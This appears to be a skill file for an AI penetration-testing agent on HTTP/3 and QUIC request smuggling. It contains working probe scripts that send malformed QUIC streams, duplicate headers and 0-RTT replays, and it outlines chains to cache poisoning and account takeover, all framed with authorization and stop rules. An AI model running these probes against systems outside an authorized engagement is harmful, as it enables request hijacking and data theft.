---
name: http3-stream-smuggling
category: vulnerabilities
aliases: ["http3-smuggling", "quic-desync", "h3-stream-teardown-desync"]
description: Use when an HTTP/3 or QUIC edge translates requests to an HTTP/1.1 or HTTP/2 back end, and stream teardown, QPACK header handling, trailer translation or 0-RTT replay desynchronizes the two parsers.
depends_on: [http2-desync, http-request-smuggling, http-desync-and-cache]
---

# HTTP/3 Stream Smuggling

H3 gives each request its own QUIC stream, and streams end independently: the client signals
end-of-stream explicitly, trailers arrive after the "end", and the edge must synthesize whatever the
back end expects, meaning a Content-Length, an EOF, or a close. Two parsers plus a translation boundary
is the classic smuggling recipe, and QUIC adds teardown signals that HTTP/1.1 has no representation for:
FIN, RESET_STREAM, STOP_SENDING, and the difference between "the stream ended" and "the message ended".

This file covers the H3-specific shapes. `http-request-smuggling` owns the CL.TE/TE.CL/TE.0 bytes,
`http2-desync` owns the H2 and h2c edge shapes and HPACK confusion, and `http-desync-and-cache` owns the
general decision tree, the framing algebra, response queue poisoning and cache interplay. Those are
cited here, never restated.

One method question decides whether the class is testable at all: what H3 client can you drive? This
image ships `curl` without HTTP/3, `node` with HTTP/2 only, and a Chromium build that speaks H3 but
reports nothing about the wire. There is no `aioquic`, no `nghttp3`, no `ngtcp2`. So discovery and the
translation differential are executable here, and the frame-level rows need a QUIC client the deployment
may not have. Both halves are written with the gate stated, because a procedure that pretends to send
QUIC frames it cannot send is worse than one that records the lane blocked.

## Ownership boundary

| Question | Owner |
|---|---|
| CL.TE, TE.CL, TE.TE, TE.0, obfuscation ladder, exact framing bytes | `http-request-smuggling` |
| Parser-pair decision tree, response queue poisoning, cache interplay, blast radius | `http-desync-and-cache` |
| H2 downgrade, h2c upgrade, HPACK dynamic-table confusion, `:authority` versus `Host` | `http2-desync` |
| Abstract one-variable differential across any two parsers | `parser-differential-kit` |
| Response-side payoff: unkeyed input stored and served to others; key-versus-routing | `cache-poisoning`, `web-cache-deception` |
| Duplicate execution from concurrency or replay, and its proof bar | `race-conditions` |
| An H3 or H2 tunnel that relays a destination as a proxy | `open-proxy` |
| WebTransport streams, datagrams, connection migration, QUIC transport security | `webtransport-quic` |
| The control pair required before any impact claim | `prerequisite-validation` |

This file owns QUIC teardown against HTTP message framing, H3 frame anomalies (trailers, unknown frames,
SETTINGS), QPACK field-line handling at the boundary, the extended CONNECT footprint, 0-RTT replay as a
desync of edge accounting, the in-image discovery and translation tests, and the gate on what is
executable here.

## When to use

Use when at least two hold: the edge advertises `alt-svc: h3` in front of an origin that looks different;
UDP 443 answers as QUIC while the app also answers over TCP; the H3 leg terminates at a CDN whose internal
hop speaks HTTP/1.1; you can drive an H3 client (`curl --http3`, `import aioquic`, or one the engagement
supplies, without which only Tests 1, 2 and the 0-RTT half of Test 7 run); and the surface tolerates
malformed requests.

Do not start when both legs are H3 end to end (no protocol change, so no translation code), when the only
path is the main site, login or checkout, when you will not record the frame lane blocked, or when a queue
shift would need a second live user. Your own second request is the only victim you may create.

## Inputs

| Input | Source | Decides |
|---|---|---|
| Protocol map: which ports speak H1, H2, H3, cleartext and TLS | `recon_run`, `list_assets`, Test 1, captured traffic | Whether a boundary exists |
| Advertised alternatives | `alt-svc`, DNS HTTPS/SVCB records where present | Where the H3 leg lives |
| A client that can emit H3 frames | `curl -V`, `python3 -c "import aioquic"` | Which tests are executable |
| Baseline bytes and cookies | `traffic_search` by host, `traffic_get`, `traffic_blob` | The request shape to reuse |
| A second request on the same connection or pool | Your own socket or account | The queue-effect observable |
| Policy bound on malformed traffic | `program_intel` `action="scope"`, then `action="detail"` | Whether frame probes are permitted |

Record the hypothesis first: edge implementation, origin implementation, the field that disagrees, the one
variable you will change.

## Mechanism table

| Mechanism | The assumption that breaks | What you observe | First test |
|---|---|---|---|
| Early FIN with a larger Content-Length | FIN means the message is complete | The origin waits for bytes that never arrive, then reads the next request as the tail of this one | Test 3 |
| FIN with more bytes than Content-Length | The edge forwards what the client sent | The edge truncates, or the origin over-reads into the next message | Test 3 |
| RESET_STREAM mid-body | A cancelled stream leaves no trace on the origin leg | The origin keeps a half-read request; a retry on a second back end consumes the rest | Test 3 |
| Trailer section after DATA | Trailers are inert after the body | A trailer field becomes a header, or starts the next request, at a lenient origin | Test 3 |
| Duplicate pseudo-field | Every parser enforces pseudo-field order and uniqueness | The edge routes or authorizes by one value, the origin by the other | Test 4 |
| Duplicated `content-length` in QPACK | H3 has one framing authority | The edge joins them and forwards `5, 9`, which an H1 parser resolves differently | Test 4 |
| Connection-specific headers | H3 forbids `connection` and `transfer-encoding` | A lenient edge copies them into the H1 leg and the origin parses chunked | Test 5 |
| Unknown frame or SETTINGS id | Unknown identifiers are ignored | The edge forwards the bytes into the H1 body instead of dropping the frame | Test 3 |
| Header block size | Front-end limits bound what reaches the origin | A per-header limit passes while the total crosses the origin's limit | Test 4 |
| 0-RTT replay | Early data executes once | A replayable state change executes twice across edge accounting and origin state | Test 6 |
| Extended CONNECT | CONNECT is for tunnels, not routing | The edge builds a tunnel to a caller-chosen destination | Test 6 |

## Where the desync lives

| Boundary | Translation | Desync shape |
|---|---|---|
| QUIC end-of-stream to H1 framing | Edge picks Content-Length, chunked, or close-delimiting | Early FIN with a longer claimed body: the front end believes more body is coming, and the back end or a retry desyncs on the next request |
| H3 trailers to H1 nothing | Trailers are legal H3, illegal after a body in H1.1 | Trailer-only requests, or trailer fields smuggled into the origin's next pipelined message |
| Pseudo-fields to headers | `:method`, `:path`, `:authority` must map exactly | A duplicated pseudo-field accepted by one parser and rejected or first-won by the other: a routing mismatch |
| Header casing | H3 requires lowercase, H1 is case-insensitive, some back ends are not | A security header is honored on one leg only |
| QPACK field lines to H1 header lines | Two field lines with one name become one rule or two | Duplicate `content-length` joined as a comma list splits into two framing readings |
| 0-RTT to replay | QUIC replays early data, the edge may not dedupe it | Replay-accepted requests desync edge accounting against origin state |
| Extended CONNECT to a tunnel | `:protocol` asks for a tunnel, not a request | An edge that honors it builds a tunnel to a destination it never validated |

## Discovery signals

| # | Signal | Where to find it | Why it matters |
|---|---|---|---|
| 1 | `alt-svc:` naming `h3` or `h3-29` | response headers on the TCP leg | The edge advertises an H3 leg in front of something else |
| 2 | UDP 443 answers a QUIC Version Negotiation packet | the probe in Test 1 | QUIC is listening, with the versions listed |
| 3 | The same host answers on TCP with a different `Server` or error shape | clean versus malformed request | A translation boundary exists |
| 4 | Trailers or unknown frames accepted without a close | a client that sends them | Trailer handling differs across the boundary |
| 5 | Content-Length synthesized by the edge | H3 leg body without a client CL | Edge-chosen framing is the desync pivot |
| 6 | QUIC 0-RTT accepted on resumption | client resumption probe | Replay desync, and its own class |
| 7 | Duplicated pseudo-fields tolerated | malformed H3 request | One side rejects, the other proceeds |
| 8 | SETTINGS show extended CONNECT enabled (0x8) | H3 SETTINGS | A tunnel acceptance path exists |

Signals 1 to 3 are inventory. A finding needs the divergence and a bounded observable, never a banner.

## Probe harness

Every block below is labelled by whether it runs in this image.

```python
# /tmp/quic_probe.py - RUNS IN THIS IMAGE. Proves QUIC is listening and which
# versions the edge supports, with no QUIC stack: a Version Negotiation packet
# is unencrypted and is the server's own answer.
import socket, struct

RESERVED = 0x1a2a3a4a          # form 0x?a?a?a?a: reserved to trigger VN
DCID, SCID = b"obsdcid0", b"obsscid0"

def vn_probe(host, port=443, timeout=3.0):
    pkt = bytes([0xCA]) + struct.pack("!I", RESERVED)
    pkt += bytes([len(DCID)]) + DCID + bytes([len(SCID)]) + SCID
    pkt += b"\x00" * (1200 - len(pkt))     # servers answer VN for >=1200 bytes
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(timeout)
    s.sendto(pkt, (host, port))
    try:
        return s.recvfrom(2048)[0]
    except socket.timeout:
        return None
    finally:
        s.close()

def parse_vn(data):
    if not data or len(data) < 7 or data[1:5] != b"\x00\x00\x00\x00":
        return None                        # not a Version Negotiation packet
    i, out = 5, []
    for _ in range(2):                     # DCID length+bytes, SCID length+bytes
        i += 1 + data[i]
    while i + 4 <= len(data):
        out.append("0x%08x" % struct.unpack("!I", data[i:i + 4])[0]); i += 4
    return out

if __name__ == "__main__":
    hit = vn_probe("TARGET_HOST")
    print("no answer" if hit is None else parse_vn(hit))
```

`0x00000001` and `0x6b3343cf` in that list mean QUIC v1 and v2. Silence is inconclusive, not a pass (see
false positives): this is the in-image replacement for "is this thing speaking QUIC", at one datagram.


```python
# /tmp/h3_client.py - GATED. Runs only when "import aioquic" succeeds. The
# frame shapes are this file's H3 rows; without aioquic they are reference.
import asyncio, ssl
from aioquic.asyncio import connect
from aioquic.asyncio.protocol import QuicConnectionProtocol
from aioquic.quic.configuration import QuicConfiguration
from aioquic.h3.connection import H3Connection

BASE = [(b":method", b"POST"), (b":scheme", b"https"),
        (b":path", b"/obs-1"), (b":authority", b"target.example")]

class Client(QuicConnectionProtocol):
    def __init__(self, *a, **kw):
        super().__init__(*a, **kw)
        self.http = H3Connection(self._quic)
        self.events = []
    def quic_event_received(self, event):
        self.events.extend(self.http.handle_event(event))

async def run(host, headers, body=b"", trailers=None):
    cfg = QuicConfiguration(is_client=True, alpn_protocols=["h3"])
    cfg.verify_mode = ssl.CERT_NONE
    async with connect(host, 443, configuration=cfg, create_protocol=Client) as c:
        sid = c._quic.get_next_available_stream_id()
        c.http.send_headers(sid, headers, end_stream=(not body and not trailers))
        if body:
            c.http.send_data(sid, body, end_stream=(trailers is None))
        if trailers:
            c.http.send_headers(sid, trailers, end_stream=True)
        c.transmit()
        await asyncio.sleep(4)
        return c.events

print(asyncio.run(run("TARGET_HOST", BASE + [(b"content-length", b"32")])))
```

Rules for every test: one variable per probe; a control that changes only that variable; the exact frame or
request bytes kept locally, because raw QUIC never reaches the capture store; and a close after the proof.
The victim-shaped follow-up is always your own second request.

## Test 1: Surface, versions and translation fingerprint

Three cheap questions in order: does the edge advertise H3, does it really speak QUIC, and does the other
leg look like a different implementation. This is the only fully executable test without an H3 client, so
run it first and record the protocol map.

```bash
# 1. Advertisement on the TCP leg.
curl -sI https://TARGET_HOST/ | grep -i '^alt-svc' || echo "no alt-svc"

# 2. Two fingerprints: the clean request and a malformed one.
curl -s -o /dev/null -D - https://TARGET_HOST/ | grep -iE '^(server|via|x-cache|age):'
printf 'GET /obs-1 HTTP/1.1\r\nHost: TARGET_HOST\r\nBad Header\r\n\r\n' \
  | nc -w 5 TARGET_HOST 443 2>/dev/null | head -5

# 3. The UDP leg.
python3 /tmp/quic_probe.py

# 4. The second leg's protocol and banner.
curl -s -o /dev/null -w 'h2=%{http_version} code=%{http_code}\n' --http2 https://TARGET_HOST/
curl -s -o /dev/null -w 'h1=%{http_version} code=%{http_code}\n' --http1.1 https://TARGET_HOST/
```

Read it as a topology, not a verdict:

- `alt-svc: h3=":443"` plus a VN answer listing versions: the H3 leg is real, so the rows in "Where the
  desync lives" are reachable in principle.
- `alt-svc` present and UDP silent: inconclusive. Some servers answer VN only for the first packet, some
  rate-limit it, a middlebox may drop the datagram.
- Neither: no H3 surface on this name. Record the pass and leave the class.
- The malformed request answered by a different product than the clean one: the boundary is visible
  before any dangerous byte.

## Test 2: The other leg, and what it can prove

An edge that turns H3 into H1 usually turns H2 into H1 with the same function, so the H2 leg is the
in-image way to watch framing synthesis, and `curl` can reach it without any hand-built frames. That
makes it a translator probe, not an H3 test: the H2 catalogue, its malformed-frame variants and its
downgrade desync belong to `http2-desync`, and the framing algebra to `http-desync-and-cache`. What this
file takes from the leg is one fact: whether the translator validates framing at all.

```bash
# The clean H2 leg, the mismatch leg, and the cleartext leg. A 400 for the
# mismatch and the same 400 for the control means the edge validates framing and
# the teardown rows are unlikely to pay; a delay means one hop waited.
curl -s --http2 -o /dev/null -w 'clean=%{http_code} t=%{time_total}\n' https://TARGET_HOST/
curl -s --http2 -o /dev/null -w 'mismatch=%{http_code} t=%{time_total}\n' \
  -X POST -H 'Content-Length: 32' --data-binary 'short' https://TARGET_HOST/
curl -s --http2-prior-knowledge -o /dev/null -w 'h2c=%{http_code}\n' http://TARGET_HOST/ || true

# The cleartext leg, same two shapes, exact bytes. A 400 from a product banner is
# a parser answering; the same status for both is not a differential.
printf 'POST /obs-2 HTTP/1.1\r\nHost: TARGET_HOST\r\nContent-Length: 32\r\n\r\nshort' \
  | nc -w 6 TARGET_HOST 80 | head -6
```

Read only three outcomes: the mismatch behaves like the control (framing validated, Test 3 is less likely
to pay), the mismatch delays or answers differently (the translator is doing framing work, so Test 3 is
worth a client), or the two legs disagree with each other (two implementations, which the protocol map
should record). Do not promote any of it to an H3 finding: the H3 rows need Test 3's gate.

## Test 3: QUIC stream teardown against message framing

The core of the file, and the test that needs a client. Four frame shapes, one variable each: FIN before
the claimed body is complete, FIN after more bytes than claimed, RESET_STREAM mid-body, and a trailer
section after a complete body.

```python
# GATED: needs aioquic. Runs from the harness module above.
import asyncio
from h3_client import run, BASE

async def teardown(host):
    return {
        "control": await run(host, BASE + [(b"content-length", b"32")], body=b"A" * 32),
        "early_fin": await run(host, BASE + [(b"content-length", b"32")], body=b""),
        "over_send": await run(host, BASE + [(b"content-length", b"4")], body=b"B" * 32),
        "trailers": await run(host, BASE + [(b"content-length", b"1")], body=b"x",
                              trailers=[(b"content-length", b"0")]),
    }

print(asyncio.run(teardown("TARGET_HOST")))
```

```python
# GATED. The RESET_STREAM row: headers without END_STREAM, a partial body, then
# a reset at the chosen offset. Call it inside the harness connection.
async def reset_mid_body(c):
    sid = c._quic.get_next_available_stream_id()
    c.http.send_headers(sid, BASE + [(b"content-length", b"64")], end_stream=False)
    c.http.send_data(sid, b"C" * 8, end_stream=False)   # 8 bytes of 64
    c.transmit(); await asyncio.sleep(0.5)
    c._quic.reset_stream(sid, 0x0)                      # RESET_STREAM mid-body
    c.transmit(); await asyncio.sleep(3)
```

What each row means when it produces a divergence:

- **Early FIN, origin waits.** The origin's H1 parser is short by the claimed bytes. If it then treats the
  next request's bytes as the tail of this body, you have smuggled a prefix; the observable is a second
  request answered with a path nobody sent.
- **Early FIN, edge retries elsewhere.** The edge gives up and retries on another back end while the first
  already consumed part of the request: state divergence across back ends, observable as a duplicate side
  effect from one client request.
- **Over-send.** The edge truncates at the declared length and forwards the rest, or forwards everything
  and lets the origin frame it. The second case is the CL.TE inversion reborn in H3.
- **RESET mid-body.** Some edges half-close the origin socket at the reset while the origin is mid-parse;
  some retry. Either way the origin keeps request state the edge thinks is gone.
- **Trailers.** A trailer field with a header-shaped name (`content-length`) is legal H3 and has no H1
  equivalent after a body. If the origin logs it as a header, or the next request starts inside it, the
  translator dropped the boundary rather than re-encoding it.

Document each row as the exact H3 frames sent, what the edge returned, and what the origin leg did, visible
through response shape, timing, or a log side channel the engagement provides. The finding is the
observable divergence, not the frame construction alone.

## Test 4: QPACK and header handling

QPACK is where H3 header handling differs from HPACK and where a translator has the most choices to get
wrong: two field lines with one name, a field line naming a static entry whose value the client overrode, a
block that arrives while the dynamic table is blocked, a name the origin compares case-sensitively.

The field-line bytes, for a library that refuses to build the malformed block for you. Every line is
QPACK with static table indices from RFC 9204 Appendix A; check that appendix before use, because the
static table is the load-bearing part.

| Field line | Bytes | Meaning |
|---|---|---|
| `:path /` | `c1` | Indexed field line, static index 1 |
| `:method GET` | `d1` | Indexed field line, static index 17 |
| `:scheme https` | `d7` | Indexed field line, static index 23 |
| `:authority <host>` | `50` then length then host | Literal field line, static name index 0 |
| Duplicate `:path /obs-4` | `51 07 2f 6f 62 73 2d 34` | Literal, static name index 1, value `/obs-4` |
| `content-length: 5` | `54 01 35` | Literal, static name index 4, value `5` |
| Second `content-length: 9` | `54 01 39` | Same name, different value: the duplicate |

```python
# GATED: needs aioquic. One HEADERS block per case; the control changes one field line.
import asyncio
from h3_client import run, BASE

async def header_cases(host):
    return {
        "control": await run(host, BASE),
        "dup_path": await run(host, BASE + [(b":path", b"/obs-4b")]),
        "dup_cl": await run(host, BASE + [(b"content-length", b"5"),
                                          (b"content-length", b"9")], body=b"12345"),
        "big_header": await run(host, BASE + [(b"x-pad", b"a" * 20000)]),
    }

print(asyncio.run(header_cases("TARGET_HOST")))
```

How to read each case:

- **Duplicate `:path`.** H3 forbids it. Some edges reject with `H3_MESSAGE_ERROR`, some take the first,
  some forward both to an H2 or H1 back end where it takes the last. When the two values resolve to
  routes with different auth, the edge routes and authorizes by one path while the origin executes the
  other. Probe with two paths where each route is identifiable (one 200 with a marker, one 404); the
  response says which parser won.
- **Duplicated `content-length`.** If the edge joins them into `5, 9`, an H1 origin has two readings of one
  header and the disagreement is a framing desync. If the edge rejects, the row is closed. If the origin
  rejects and the edge does not, the edge is the lenient parser: that is the finding's shape.
- **Header size.** A per-header limit that passes while the total crosses the origin's limit yields a
  request the edge accepted and the origin rejects, or a truncated block. The pad length where it flips is
  the threshold; record it.
- **Blocked dynamic table.** An edge that forwards a block whose encoder-stream data has not arrived can
  make the origin report a decompression failure for a request it accepted. A comparison point, not a
  payload.

## Test 5: Connection-specific headers and the H1 leg

H3 forbids connection-specific header fields; a request carrying `connection` or `transfer-encoding` is
malformed and the stream should fail. The desync appears when an edge copies the client's header set into
the H1 leg unfiltered, because then the origin parses `transfer-encoding: chunked` on a body the edge
framed with Content-Length. That is a TE.0/TE.CL hybrid created at the H3 boundary; the framing algebra
is `http-desync-and-cache` and the exact variant bytes are `http-request-smuggling`.

```python
# GATED: needs aioquic. One illegal header per case; the control is the same call without it.
import asyncio
from h3_client import run, BASE

async def connection_cases(host):
    return {
        "illegal": await run(host, BASE + [(b"transfer-encoding", b"chunked"),
                                           (b"connection", b"keep-alive")],
                             body=b"0\r\n\r\n"),
        "cl_plus_te": await run(host, BASE + [(b"content-length", b"4"),
                                              (b"transfer-encoding", b"chunked")],
                                body=b"1\r\nA\r\n0\r\n\r\n"),
    }

print(asyncio.run(connection_cases("TARGET_HOST")))
```

- An `H3_MESSAGE_ERROR` and a closed stream for every case: the edge enforces the rule. Record the pass.
- A normal response with an origin-side error or a timeout: the edge forwarded the illegal headers and the
  origin did something with them. That is the positive signal, and the next step is the framing
  differential, not a bigger payload.
- The same request over the H2 face behaving identically is strong evidence the filter is missing from the
  shared translator rather than only from the H3 parser.

## Test 6: Extended CONNECT and 0-RTT replay

Two H3 features that are not framing but are desync-adjacent, one bounded probe each.

**Extended CONNECT.** SETTINGS `ENABLE_CONNECT_PROTOCOL` (0x8) lets a client ask for a tunnel with
`CONNECT` plus `:protocol`. An edge that honors it has built a proxy path; destination validation and the
trust position are `open-proxy` method, and this file records that the path exists. The gate is the same as
every other H3 row: no QUIC client, no test, and over H2 the shape is RFC 8441, which node's http2 client
will not emit either.

**0-RTT replay.** QUIC early data can be replayed by whoever captures it; if the edge accepts early data
without deduplicating, a state-changing request executes twice. The proof shape is a duplicate *accepted*
state change, not a duplicate response, and that judgement is `race-conditions`.

```python
# GATED: needs aioquic with a stored session ticket. Two connections, the second
# resuming with the captured ticket; both send the same state-changing request.
import asyncio
from h3_client import run, BASE

async def replay(host):
    first = await run(host, BASE + [(b":path", b"/obs-6")], body=b"op=create")
    second = await run(host, BASE + [(b":path", b"/obs-6")], body=b"op=create")
    return first, second

print(asyncio.run(replay("TARGET_HOST")))
```

Read it strictly: two accepted executions of one intent, on your own account, is the finding. A duplicate
response with one execution is a retry. Anything touching another user's state is an incident and a stop.

## Test 7: The bounded victim and cache step

Only after a divergence exists in Tests 2 to 6. One follow-up request on the same connection or pool is
the entire victim budget: it is your own second request, used as the observable.

```python
# GATED: needs the H3 client. Poison, then ONE ordinary follow-up, then close.
import asyncio
from h3_client import run, BASE

async def bounded(host):
    poison = await run(host, BASE + [(b"content-length", b"64")], body=b"")
    follow = await run(host, BASE + [(b":path", b"/obs-7-follow")])
    return poison, follow

print(asyncio.run(bounded("TARGET_HOST")))
```

The in-image substitute and its limit: the H2-face version of the same pair shows the translator's queue
behaviour, which is `http-desync-and-cache` Test 5 territory. It cannot prove the H3 stream did it. Use it
to decide whether a QUIC test is worth the cost, never as the finding.

```bash
# RUNS IN THIS IMAGE: duplicate execution on a plain endpoint, which is how this
# class often becomes reportable without any H3 framing at all.
curl -s -o /dev/null -w 'first=%{http_code}\n' -X POST "https://TARGET_HOST/api/obs-7?op=create"
curl -s -o /dev/null -w 'second=%{http_code}\n' -X POST "https://TARGET_HOST/api/obs-7?op=create"
```

If a cache header on the poisoned path moves on a fetch you did not send, stop and route the cache half to
`cache-poisoning`: the stored object changes who is affected before it changes severity.

## Decision tree

Walk top to bottom and stop at the first branch that answers.

1. **Is there an H3 leg?** `alt-svc` plus a VN answer, or a captured client that negotiated h3. No leg means
   no boundary: record the pass.
2. **Do you have a QUIC client?** If not, run Tests 1 and 2, record the frame rows as blocked with the
   exact gate, and stop claiming anything about H3 framing.
3. **Is the other leg a different implementation?** A different `Server`, `Via`, error body or timeout
   shape. Both legs H3 means the class does not apply.
4. **Which boundary?** Teardown, trailers, QPACK/pseudo-field, connection-specific headers, extended
   CONNECT, or 0-RTT. One row per experiment, one variable.
5. **Did the edge validate?** A clean `H3_MESSAGE_ERROR` or stream reset closes that row, not the class.
6. **Did the origin see something else?** A delay, a second response, a foreign path, a 400 naming a
   header. That is the divergence; capture the transcript and the follow-up.
7. **Is a victim step safe and bounded?** One follow-up on your own connection or account. If not, record
   blocked with the reopen condition instead of poisoning a live key.

## Validation

1. Prove the protocol map: the H3 advertisement, the QUIC versions, and the two implementations with their
   fingerprints. That is the control showing the boundary exists.
2. Prove the differential pair byte for byte: same request, one variable, two behaviours, one transcript.
   For an H3 row that means the frame transcript and the response.
3. Prove the translation: which field or teardown signal the edge synthesized and what the origin then did.
   A stream reset with no origin-side effect proves only that the edge is strict.
4. Prove the server-side effect: the smuggled request ran, the queue shifted, or the routing decision was
   made on a different path than the origin executed. Marker paths and nested status lines are the cheap
   observables.
5. Prove the victim step with a control that does not reproduce it, then stop: one follow-up, one clean
   request, one close.
6. Reproduce once, bounded, same marker scheme, no escalation.

## False positives

- The edge rejecting malformed frames cleanly, with a connection close or an H3 `MALFORMED_FRAME` class
  error: spec behaviour. Read the error code before calling it a finding.
- A timeout explained by back-end slowness. A strict parser and a slow back end look identical from one
  request; the control pair separates them.
- A CDN deployment where both legs are H3 end to end: no protocol change, so nothing here applies however
  the frames are shaped.
- A duplicate response with one executed state change: a retry, not 0-RTT replay.
- Silence on the UDP probe: inconclusive. VN is a MAY, middleboxes drop UDP, rate limits exist.
- A marker reflected in your own response: reflection is not a smuggled request.
- An H2-face divergence reported as an H3 finding. The translator is shared, the client is not.
- A browser that negotiated h3 and rendered your page: delivery, not desync.

## Chain to impact

**Desync to cache poisoning to mass XSS.** An inner `GET` for a JavaScript path is stored under the key
every user requests, with an attacker-chosen body. The stored-payload half is `cache-poisoning`; the H3
route is this file.

**Desync to request hijacking to account takeover.** A smuggled request captures a victim's request bytes,
including a session cookie, or reuses that cookie on an attacker-controlled path. One capture proves the
class.

**Duplicate `:path` to auth bypass.** The edge authorizes `/public/x` and the origin executes `/admin/x`, or
the reverse. The pair of responses is the finding; the routing model is `auth-bypass` once the
disagreement is proved.

**0-RTT replay to duplicate state changes.** One intent executes twice: a coupon, a transfer, an invite, a
vote. The proof bar is `race-conditions`: multiple accepted state changes, then one ordinary follow-up
showing the corrupted value is authoritative.

**Extended CONNECT to an open tunnel.** The edge honors `:protocol` and the destination is a host the
caller chose. Destination validation, reach and the honest impact gate are `open-proxy`.

## Evidence bar

A finding needs five artifacts; missing one downgrades it to a lead.

| Artifact | What it must show | Source |
|---|---|---|
| Protocol map | The H3 advertisement, the QUIC versions, the second implementation's fingerprint | Test 1 output; `traffic_get` of the TCP leg |
| Frame transcript | The exact H3 or H2 frames sent and what came back | Local capture; raw sockets are not in the store |
| Divergence | The one variable changed and the two behaviours | The pair of responses |
| Server-side effect | The smuggled request ran, the routing split, or the state changed twice | Marker path, foreign response, second accepted write |
| Victim control | One bounded follow-up showing the effect, and a clean request that does not | Your own second request |

Leads only, never findings: an `alt-svc` header; a VN answer; a clean malformed-frame rejection; a timeout
with no control pair; a duplicate response with one execution; an H2-face divergence; a browser render over
h3; anything that disappears when connection reuse is disabled.

## Platform execution path

1. `chain-building` with `vulnclass="request-smuggling"` for the chain skeleton and proof bar; pass
   `text` with the H3 or QUIC description when the name does not resolve.
2. `program_intel` `action="scope"` with `platform` and `handle` to confirm the hosts, the UDP port and
   malformed-traffic testing are in scope and payable; `action="detail"` when policy is contested.
3. `traffic_search` with `host` and `body_contains` (a `Server` string, a marker path, an `H3_` error name)
   for the leg that reached the edge; `traffic_get` with the row `id`; `traffic_blob` with the `hash` when a
   body was truncated. Raw QUIC is not recorded, so the local transcript is the primary artifact and
   attaches to the fact.
4. `obsidra_test_account` `action="plan"` with `host` or `signup_url`, then `action="register"` with
   `max_accounts=2` when a victim or duplicate-execution proof needs two identities; `action="list"` with
   `reveal=true` only for replay; `action="delete"` at the end.
5. `oob_create` with a `purpose` such as "smuggled request reaching a collaborator from the origin leg" and
   a short `ttl_minutes`; read `configured` first, then `oob_hits` with `token`, `after_id` and
   `wait_seconds`. Quote `remote_addr`, `user_agent` and headers when a callback is the observable.
6. `browser_session` `action="open"`, then `action="navigate"` with the target URL to exercise the H3 leg as
   a real client would, `action="checkpoint"` and `action="screenshot"` for evidence, `action="har"` when
   request order matters. It reports no wire protocol detail, so it proves delivery, not framing.
7. `insert_assets` for the surface: one `endpoint` asset with `url`, upper-case `method` and `params` as
   `{location, name, value, type}`; a `service` asset for a proven origin leg only.
8. `record_fact` once per verdict: `summary` the protocol map and verdict, `detail` the frames, the one
   variable and the divergence, `evidence` the one line with the observable, `confidence` `observed` or
   `inferred`. A blocked frame lane is a fact with its gate named, not silence.
9. `report_finding` with `vulnclass`, a title-style `name` within 96 characters, `severity`, `summary`,
   `evidence`, `description` (which two parsers disagree and on what), `impact` (whose request, whose
   state, which privilege) and `remediation`; `traffic_refs` roles `baseline`, `proof`, `verification`,
   `supporting`.
10. `bind_finding_traffic` with the standalone `finding_id` and the verified refs; then
    `get_finding_traffic` and `update_finding_report` with the `evidence_version` actually read, after
    `list_findings` or `list_task_findings` rules out a duplicate family.
11. `honeypot_check` before the first probe on an unfamiliar host; `update_finding_escalation` and
    `confirm_finding_escalation` when the chain reaches another user's request or a shared cache.

## Blast radius and stop rules

1. One stream, one variable, one follow-up. A desync lives on a connection the edge may share, so the
   poison and the observation are yours and nothing else.
2. Never leave a half-open stream, tunnel or upgraded connection behind: an abandoned teardown probe keeps
   state on the edge that is not yours.
3. Do not test login, checkout or the main page. A queue shift there reaches users you were authorised to
   learn about, not to affect.
4. Cap malformed-traffic volume at a handful of probes per row, then record. Frame fuzzing is a different
   engagement with a different authorisation.
5. Stop on the first foreign response, foreign session identifier or other tenant's object. Retain nothing,
   report the class with the window.
6. If the browser is the only client the frame rows are not testable: record the blocked fact with the
   gate, and do not dress an H2 result up as H3.
7. When a row is closed by a clean spec error, write it down. A strict edge is a result for that row.

When the safe test is impossible the verdict is a recorded blocked fact:
`record_fact(summary="h3 frame rows blocked: no QUIC client in the deployment",
detail="alt-svc h3 plus a VN answer confirm the H3 leg; curl has no http3 and aioquic is absent, so the
teardown rows are reference only", confidence="observed")`. Reopen when a client exists.

## Anti-patterns

- Sending malformed H3 frames from a client you do not have, or claiming you did.
- Reporting an H2-face divergence as an H3 finding. The protocol you exercised is the protocol in the
  report.
- Calling a clean `H3_MESSAGE_ERROR` a vulnerability. Strictness is the fix, not the bug.
- Treating a timeout as a desync without the control pair.
- Probing streams on a shared production connection to watch a real user's request.
- Reporting the `alt-svc` header or the VN answer as the finding. Topology starts the chain.
- Ignoring the cache header on the poisoned path, which changes who is affected before severity.
- Reading a foreign response past the status line that proves the queue shifted.

## Corpus basis

Mechanisms above that come from a public write-up, with the record id in `WRITEUP-CORPUS.jsonl`:

| Id | What it establishes here |
|---|---|
| `vendor-004` | Parser and semantic ambiguity dominated the 2024 index, with protocol-level smuggling and TE.0 live, and a researcher who reasoned TE.0 unexploitable was wrong. A framing family is retired by a probe, not reasoning: basis of the row-by-row pass rule. |
| `vendor-005` | The 2025 index names HTTP/2 CONNECT as live, nominates malformed-chunk desync, and argues channel-first testing. Basis of extended CONNECT and of enumerating observables before calling a surface dead. |
| `vendor-019` | A TLS-terminating edge copied an oversized Authorization header into a fixed buffer; the analysis notes per-header versus total limits. Basis of the Test 4 header-size case. |
| `vendor-021` | The same back end was reachable through a weaker listener, rule or origin, so the protected rule was not the only door. Basis of the duplicate `:path` routing split. |
| `vendor-013` | An authorization predicate compared a stale shadow copy, so a default state satisfied it. Basis of the 0-RTT shape: two representations of one fact diverging. |
| `synack-067` | Validation ran before mutation with no transactional coupling, so concurrent requests each validated the same state. Basis of the 0-RTT proof bar: multiple accepted state changes, then one follow-up. |
| `vendor-003` | Response order beat absolute timing once jitter was removed. Basis of the measurement discipline: order and follow-up shape, not raw latency. |

## Handoff

| Directory | What it owns after this skill |
|---|---|
| `http-request-smuggling` | CL.TE/TE.CL/TE.0 bytes, obfuscation ladder, pair matrix |
| `http-desync-and-cache` | Decision tree, framing algebra, queue poisoning, cache interplay, blast radius |
| `http2-desync` | H2 downgrade, h2c, HPACK confusion, `:authority` versus `Host` |
| `cache-poisoning`, `web-cache-deception` | The stored-payload and key-versus-routing halves |
| `race-conditions` | Duplicate execution and its proof bar when 0-RTT is not the mechanism |
| `open-proxy` | Destination validation, reach and the impact gate for a CONNECT tunnel |
| `auth-bypass` | The authorization model once a routing split is proved |
| `class-evidence-gate` | Turning five artifacts into an accepted finding |

## Exit criteria

- The protocol map is recorded: H3 advertised or not, QUIC versions from the VN answer or a clean
  inconclusive, and the second leg's fingerprint.
- The capability gate is recorded honestly: which tests ran, which are blocked, what would unblock them.
- One boundary row was exercised as a differential pair, one variable changed, result observed.
